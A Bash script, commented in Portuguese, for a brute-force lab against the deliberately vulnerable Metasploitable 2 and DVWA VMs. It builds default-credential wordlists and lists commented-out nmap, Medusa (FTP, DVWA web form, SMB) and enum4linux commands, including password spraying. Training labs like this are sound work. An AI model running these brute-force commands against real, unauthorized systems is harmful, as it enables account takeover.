#!/usr/bin/env bash
# =============================================================================
#  lab.sh - Comandos do laboratorio de forca bruta com Medusa + Kali Linux
#  USO EXCLUSIVO EM LABORATORIO ISOLADO (rede host-only), contra VMs proprias
#  propositalmente vulneraveis (Metasploitable 2 / DVWA).
#
#  Estes sao os comandos executados no laboratorio documentado no README.
#  Rode cada bloco conscientemente, ajustando o IP do alvo se necessario.
# =============================================================================

ALVO="192.168.56.101"

# ----- Preparacao: pasta e wordlists -----------------------------------------
mkdir -p ~/lab && cd ~/lab || exit 1
printf "msfadmin\nuser\nadmin\nroot\nservice\npostgres\nsys\nklog\nftp\nguest\n" > users.txt
printf "123456\npassword\nadmin\nroot\ntoor\nqwerty\nuser\nservice\npostgres\nmsfadmin\n" > passwords.txt

# ----- Passo 0: conectividade ------------------------------------------------
# ping -c 3 "$ALVO"

# ----- Passo 1: reconhecimento -----------------------------------------------
# nmap -sV -p 21,80,139,445 "$ALVO"

# ----- Cenario 1: FTP ----------------------------------------------------------
# medusa -h "$ALVO" -u msfadmin -P passwords.txt -M ftp -t 4 -f
# ftp "$ALVO"      # validacao manual: msfadmin / msfadmin

# ----- Cenario 2: DVWA (web-form) ---------------------------------------------
# curl -s -c cookie.txt -d "username=admin&password=password&Login=Login" \
#   "http://$ALVO/dvwa/login.php" -o /dev/null
# SESS=$(grep PHPSESSID cookie.txt | awk '{print $7}'); echo "$SESS"
# medusa -h "$ALVO" -u admin -P passwords.txt -M web-form \
#   -m FORM:"/dvwa/vulnerabilities/brute/" \
#   -m FORM-DATA:"get?username=&password=&Login=Login" \
#   -m DENY-SIGNAL:"incorrect" \
#   -m CUSTOM-HEADER:"Cookie: PHPSESSID=$SESS; security=low" -t 2 -f

# ----- Cenario 3: SMB (enumeracao + password spraying) -------------------------
# enum4linux -U "$ALVO" | grep "user:"
# medusa -h "$ALVO" -U users.txt -p msfadmin -M smbnt -t 1

echo "[*] Wordlists criadas em ~/lab. Descomente e rode cada bloco conforme a etapa."
